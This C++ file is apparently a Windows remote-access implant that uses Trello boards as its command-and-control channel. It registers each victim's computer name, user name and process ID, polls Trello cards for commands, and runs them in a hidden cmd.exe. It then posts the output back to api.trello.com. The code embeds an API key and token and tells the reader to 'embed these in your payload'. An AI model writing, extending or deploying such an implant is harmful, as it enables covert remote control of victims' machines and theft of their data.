// target.cpp (interactive version)
// Compile: cl /EHsc target.cpp /link winhttp.lib

#include "http_utils.h"
#include <cstdio>
#include <thread>
#include <chrono>
#include <iostream>
#include <vector>
#include <string>
#include <windows.h>
// #pragma comment(linker, "/SUBSYSTEM:WINDOWS")

// --- Configuration (embed these in your payload) ---

// API_KEY: this identifies your Trello application
const std::string API_KEY  = "a2375382ce03d69998c5f008cea2d7fa";
// TOKEN: this is your Trello user token, which allows access to your boards and lists
const std::string TOKEN    = "ATTA2fca34e54d2c1c8c415d35b806fd182c0ac1f2b5f92e555c4f0c53b3df5c75e4B1BBAEDA";
// BOARD_ID: this is the ID of the board where you want to manage cards
const std::string BOARD_ID = "6a6ca45a299da9a935611c82";
// STATUS_LIST_ID: this is the ID of the list where you will post commands
const std::string STATUS_LIST_ID = "6a6ca4a36f0fdda9c3e26595";
// RESULTS_LIST_ID: this is the ID of the list where you will fetch results
const std::string RESULTS_LIST_ID  = "6a7590bd3bc472c4c06ab974";


// --- Global session handles ---
HANDLE g_hShellStdinWrite  = NULL;
HANDLE g_hShellStdoutRead  = NULL;
HANDLE g_hShellProcess     = NULL;
bool   g_sessionActive     = false;

// Unique marker to signal end of command output
const std::string END_MARKER = "___CMD_END___";

const int HEARTBEAT_TIMEOUT = 120;

// --- Helpers (BuildPath, JsonEscape, ExecCommand, PostResults, DeleteCommandCard) unchanged ---
// ... (keep them from your original target.cpp) ...
// For brevity, I include only the modified ExecCommand and the new session functions.

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint;
    if (full.find('?') != std::string::npos)
        full += "&key=" + API_KEY + "&token=" + TOKEN;
    else
        full += "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

// [NEW] Start a persistent cmd.exe and set up pipes
bool StartSession() {
    if (g_sessionActive) return true; // already active

    // Input Pipe (Stdin): Receives data from the main program (hChildStdinWrite) and sends it to cmd.exe (hChildStdinRead).
    HANDLE hChildStdinRead, hChildStdinWrite;

    // Output Pipe (Stdout): Captures output from cmd.exe (hChildStdoutWrite) and sends it to the main program (hChildStdoutRead).
    HANDLE hChildStdoutRead, hChildStdoutWrite;

    // SECURITY_ATTRIBUTES sa: Setting bInheritHandle = TRUE allows child processes created by this process to inherit handles created with these attributes.
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };

    if (!CreatePipe(&hChildStdoutRead, &hChildStdoutWrite, &sa, 0)) return false;
    if (!CreatePipe(&hChildStdinRead, &hChildStdinWrite, &sa, 0)) {
        CloseHandle(hChildStdoutRead);
        CloseHandle(hChildStdoutWrite);
        return false;
    }

    // Ensure the write end of stdin and read end of stdout are not inherited

    // Purpose: Prevents deadlocks and resource leakage.

    // Why this is needed: By default, all handles created with sa are set to be inherited by the child process. However, the child process (cmd.exe) only needs hChildStdinRead and hChildStdoutWrite.

    // Calling SetHandleInformation with a flag of 0 ensures the parent's control handles (hChildStdinWrite and hChildStdoutRead) remain private to the parent process.
    SetHandleInformation(hChildStdinWrite, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(hChildStdoutRead, HANDLE_FLAG_INHERIT, 0);

    PROCESS_INFORMATION pi = {0};
    STARTUPINFO si = { sizeof(si) };
    // STARTF_USESTDHANDLES: Tells the OS to use the handle values specified in hStdInput, hStdOutput, and hStdError instead of standard console windows.
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    // SW_HIDE: Starts the child process with a hidden window, preventing cmd.exe from popping up on the user's screen.
    si.wShowWindow = SW_HIDE;
    // hStdInput is bound to the read-end of the Stdin pipe.
    si.hStdInput  = hChildStdinRead;
    // hStdOutput and hStdError are both bound to the write-end of the Stdout pipe
    si.hStdOutput = hChildStdoutWrite;
    si.hStdError  = hChildStdoutWrite;   // stderr goes to same pipe

    //std::string cmdLine = "cmd.exe";
    std::string cmdLine = "cmd.exe /D /Q";
    std::vector<char> cmdBuf(cmdLine.begin(), cmdLine.end());
    cmdBuf.push_back('\0');

    // CreateProcess Parameters:

    // bInheritHandles = TRUE: Instructs Windows to copy all inheritable handles into the new process environment.

    // cmdBuf: A mutable C-style string containing "cmd.exe". CreateProcess requires a non-const buffer for command-line execution parameters.

    // When this executes, Windows launches cmd.exe in the background with its input and output redirected into our created pipes.

    // std::cout << "[*] Starting cmd.exe session...\n";

    if (!CreateProcess(NULL, cmdBuf.data(), NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(hChildStdinRead);
        CloseHandle(hChildStdinWrite);
        CloseHandle(hChildStdoutRead);
        CloseHandle(hChildStdoutWrite);
        return false;
    }

    // std::cout << "[+] cmd.exe session started.\n";

    // Close the ends we don't need
    CloseHandle(hChildStdinRead);
    CloseHandle(hChildStdoutWrite);

    // Store the handles we'll use
    g_hShellStdinWrite = hChildStdinWrite;
    g_hShellStdoutRead = hChildStdoutRead;
    g_hShellProcess    = pi.hProcess;
    CloseHandle(pi.hThread);   // we don't need the thread handle
    g_sessionActive = true;
    return true;
}

// [NEW] Stop the persistent shell
void StopSession() {
    if (!g_sessionActive) return;

    // Try graceful exit first
    std::string exitCmd = "exit\r\n";
    DWORD written;
    WriteFile(g_hShellStdinWrite, exitCmd.c_str(), (DWORD)exitCmd.size(), &written, NULL);

    // Wait a moment, then terminate
    WaitForSingleObject(g_hShellProcess, 2000);
    TerminateProcess(g_hShellProcess, 0);

    CloseHandle(g_hShellStdinWrite);
    CloseHandle(g_hShellStdoutRead);
    CloseHandle(g_hShellProcess);

    g_hShellStdinWrite = NULL;
    g_hShellStdoutRead = NULL;
    g_hShellProcess    = NULL;
    g_sessionActive    = false;
}

// [NEW] Feed a command to the live shell and return its output

std::string FeedCommand(const std::string& cmd) {
    if (!g_sessionActive) return "No active session";

    std::string fullCmd = cmd + " & echo " + END_MARKER + "\r\n";
    std::cout << "[*] Sending command: " << fullCmd << std::endl;

    DWORD written;
    if (!WriteFile(g_hShellStdinWrite, fullCmd.c_str(), (DWORD)fullCmd.size(), &written, NULL)){
        std::cerr << "[-] Error: Failed to write to shell stdin.\n";
        return "Write to shell failed";
    }

    std::string output;
    char buf[4096];
    DWORD read;
    DWORD bytesAvail = 0;

    // Read output until we see the marker
    while (ReadFile(g_hShellStdoutRead, buf, sizeof(buf), &read, NULL) && read > 0) {
        output.append(buf, read);
        std::cout << "[*] Read " << read << " bytes from shell stdout.\n";

        //1. Stop when the marker appears (even if there is no preceding \r\n)
        if (output.find(END_MARKER) != std::string::npos) {
            
            // 2. Give cmd.exe a tiny fraction of a second to push the trailing prompt (e.g., C:\>) into the pipe
            std::this_thread::sleep_for(std::chrono::milliseconds(50));
            
            // 3. Drain the pipe of the leftover prompt so it doesn't pollute your NEXT command
            while (PeekNamedPipe(g_hShellStdoutRead, NULL, 0, NULL, &bytesAvail, NULL) && bytesAvail > 0) {
                if (ReadFile(g_hShellStdoutRead, buf, sizeof(buf), &read, NULL) && read > 0) {
                    output.append(buf, read);
                }
            }
            break;
        }
    }

    std::cout << "[*] Received raw output size: " << output.size() << std::endl;

    // 4. Remove the marker and everything after it (which safely erases the drained prompt too)
    size_t markerPos = output.find(END_MARKER);
    if (markerPos != std::string::npos) {
        output.erase(markerPos);
        
        // Clean up any trailing newline left immediately before the marker
        while (!output.empty() && (output.back() == '\n' || output.back() == '\r')) {
            output.pop_back();
        }
    }
    
    std::cout << "[*] Final output after cleanup:\n" << output << std::endl;
    return output;
}

// Post results to the Trello API
// Returns the Trello card ID if successful, empty string otherwise.
std::string PostResults(const std::string& command, const std::string& result, const std::string& RESULTS_LIST_ID) {
    // 1. Build JSON body
    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(RESULTS_LIST_ID) +
        "\",\"name\":\"" + JsonEscape(command.substr(0, 50)) +   // limit name length
        "\",\"desc\":\"" + JsonEscape(result) + "\"}";

    // 2. URL only contains auth
    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());

    // 3. POST with JSON body
    std::string response = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);

    return response;

    // Optional: check response for errors (debug)
    // printf("PostResults response: %s\n", response.c_str());
}

void DeleteCommandCard(const std::string& cardId) {
    std::string deletePath = "/1/cards/" + cardId;
    std::wstring wDeletePath = BuildPath(deletePath);
    HttpDelete(L"api.trello.com", wDeletePath.c_str());
}

std::string GetSystemName() {
    char buf[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(buf);
    GetComputerNameA(buf, &size);
    return std::string(buf);
}

std::string GetUserName() {
    char buf[256];
    DWORD size = sizeof(buf);
    GetUserNameA(buf, &size);
    return std::string(buf);
}

std::string GetPID() {
    return std::to_string(GetCurrentProcessId());
}

// Posts system configuration to the registration inbox (RESULTS_LIST_ID)
// Returns the Trello card ID if successful, empty string otherwise.
std::string PostSystemConfig(const std::string& sysName,
                            const std::string& userName,
                            const std::string& pid) {
    // 1. Build the card name: systemName|userName|pid
    std::string cardName = sysName + "|" + userName + "|" + pid;

    // 2. Construct JSON body (description can be empty or contain extra info)
    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(RESULTS_LIST_ID) +
        "\",\"name\":\"" + JsonEscape(cardName) +
        "\",\"desc\":\"\"}";   // or add machine details here

    // 3. POST the card
    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string response = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);

    // 4. Extract and return the card's ID from the JSON response
    size_t pos = response.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;                           // skip `"id":"`
        size_t end = response.find("\"", pos);
        if (end != std::string::npos)
            return response.substr(pos, end - pos);
    }
    return "";   // failure
}

// --- Main loop (modified) ---

//int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
int main() {

    std::string sysName  = GetSystemName();
    std::string userName = GetUserName();
    std::string pid      = GetPID();

    std::string myCardId = PostSystemConfig(sysName, userName, pid);
    if (myCardId.empty()) {
        // Handle error – maybe retry later
        Sleep(5000);
        return 1;
    }
    // myCardId now contains the Trello card ID of this target's registration card.
    std::cout << "[+] Registration card posted: " << myCardId << std::endl;

    std::string cmdListId, resListId;
    bool gotLists = false;

    while (!gotLists) {
        // Fetch ONLY our registration card (by its ID) to see if description is updated
        std::string cardPath = "/1/cards/" + myCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wCardPath(cardPath.begin(), cardPath.end());
        std::string cardJson = HttpGet(L"api.trello.com", wCardPath.c_str());

        if (!cardJson.empty()) {
            // Extract the "desc" field from the card JSON
            std::string desc = JsonExtractString(cardJson, "desc");
            std::cout << "Description: " << desc << std::endl;
            // Check if it contains our list IDs
            size_t p1 = desc.find("\"cmdListId\":\"");
            size_t p2 = desc.find("\"resListId\":\"");
            if (p1 != std::string::npos && p2 != std::string::npos) {
                p1 += 13;                           // skip "cmdListId":"
                size_t e1 = desc.find("\"", p1);
                cmdListId = desc.substr(p1, e1 - p1);
                std::cout << "Command card ID: " << cmdListId << std::endl;

                p2 += 13;                           // skip "resListId":"
                size_t e2 = desc.find("\"", p2);
                resListId = desc.substr(p2, e2 - p2);
                std::cout << "Result card ID: " << resListId << std::endl;

                gotLists = true;
                std::cout << "[+] Received private lists: CMD=" << cmdListId << " RES=" << resListId << std::endl;
            }
        }

        if (!gotLists) {
        std::cout << "[*] Waiting for attacker to provision lists...\n";
            Sleep(5000);   // check every 5 seconds
        }

    }
    std::string targetKey = sysName + "|" + userName + "|" + pid;

    // ------------------------------------------------------------
    // Post a status message to our new result list
    // ------------------------------------------------------------
    std::string statusCardId;
    std::string resp = PostResults(targetKey, "Target has started polling on the Command list", STATUS_LIST_ID);
    if (resp.empty()) {
        std::cerr << "[-] Error: Failed to post status message.\n";
        return 1;
    }
    std::cout << "[+] Status message posted: " << resp << std::endl;
    size_t pos = resp.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = resp.find("\"", pos);
        if (end != std::string::npos){
            statusCardId = resp.substr(pos, end - pos);
        }
    }
    // ------------------------------------------------------------
    // Main command polling loop (using private command list)
    // ------------------------------------------------------------
    auto lastHeartbeat = std::chrono::steady_clock::now();
    while (true) {
        std::cout << "[*] Polling for commands on private list...\n";
        std::string listPath = "/1/lists/" + cmdListId + "/cards?filter=open";
        std::wstring wListPath = BuildPath(listPath);
        std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());

        // Heartbeat: update the status card every 30 seconds
        auto now = std::chrono::steady_clock::now();
        if (std::chrono::duration_cast<std::chrono::seconds>(now - lastHeartbeat).count() > 30) {
            lastHeartbeat = now;

            // Update the card description with current Unix timestamp
            std::string putPath = "/1/cards/" + statusCardId + "?key=" + API_KEY + "&token=" + TOKEN;
            std::wstring wPutPath(putPath.begin(), putPath.end());
            std::string putBody = "{\"desc\":\"" + std::to_string(std::time(nullptr)) + "\"}";
            HttpPut(L"api.trello.com", wPutPath.c_str(), putBody);
            std::string desc = JsonExtractString(putBody, "desc");
            std::cout << "[*] Heartbeat sent to status card." << desc << std::endl;
        }
        std::this_thread::sleep_for(std::chrono::seconds(5));
    }

    // Now we have cmdListId and resListId, we can start the interactive shell session

    while (false) {  // Change to true for persistent polling
        // Polling: The while (true) loop keeps the program running indefinitely.

        // Fetching Tasks: Every iteration constructs an HTTP GET request to Trello's API to fetch open cards from the specified list (COMMANDS_LIST_ID).

        // Error / Empty Check: If cardsJson returns empty (e.g., due to a network error or empty list), the application sleeps for 5 seconds using std::this_thread::sleep_for and restarts the loop.

        std::cout << "[*] Polling for commands...\n";
        std::string listPath = "/1/lists/" + cmdListId + "/cards?filter=open";
        std::wstring wListPath = BuildPath(listPath);
        std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
        if (cardsJson.empty()) {
            std::this_thread::sleep_for(std::chrono::seconds(5));
            continue;
        }

        // Extraction: The program parses the returned JSON array to extract the ID of the card and its Name (which holds the text command to be executed).

        // Queue Handling: It processes the first card in the list (cardIds[0] and cardNames[0]).

        std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
        std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");

        if (!cardIds.empty()) {
            std::cout << "[*] Command ID: " << cardIds[0] << std::endl;
            std::string cmdId   = cardIds[0];
            std::cout << "[*] Command Name: " << cardNames[0] << std::endl;
            std::string command = cardNames[0];

            // [NEW] Session control commands
            if (command == "!session_start") {
                if (!g_sessionActive) {
                    if (StartSession()) {
                        PostResults("!session_start", "Session started.", resListId);
                    } else {
                        PostResults("!session_start", "Failed to start session.", resListId);
                    }
                } else {
                    PostResults("!session_start", "Session already active.", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "!session_stop") {
                if (g_sessionActive) {
                    StopSession();
                    PostResults("!session_stop", "Session stopped.", resListId);
                } else {
                    PostResults("!session_stop", "No active session.", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (g_sessionActive) {
                // Feed command to the live shell
                std::string result = FeedCommand(command);
                // If the shell died unexpectedly, clean up
                DWORD exitCode;
                if (!GetExitCodeProcess(g_hShellProcess, &exitCode) || exitCode != STILL_ACTIVE) {
                    StopSession();
                    result += "\n[Shell terminated unexpectedly]";
                }
                PostResults(command, result, resListId);
                DeleteCommandCard(cmdId);
            }
        }

        std::this_thread::sleep_for(std::chrono::seconds(5));
    }
    return 0;
}